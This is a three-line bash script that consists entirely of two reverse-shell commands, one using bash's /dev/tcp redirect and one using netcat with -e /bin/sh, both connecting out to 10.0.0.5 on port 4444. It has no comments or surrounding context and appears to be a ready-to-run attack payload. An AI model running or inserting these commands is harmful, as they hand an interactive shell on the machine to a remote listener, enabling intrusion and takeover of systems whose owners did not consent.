#!/usr/bin/env bash
bash -i >& /dev/tcp/10.0.0.5/4444 0>&1
nc -e /bin/sh 10.0.0.5 4444
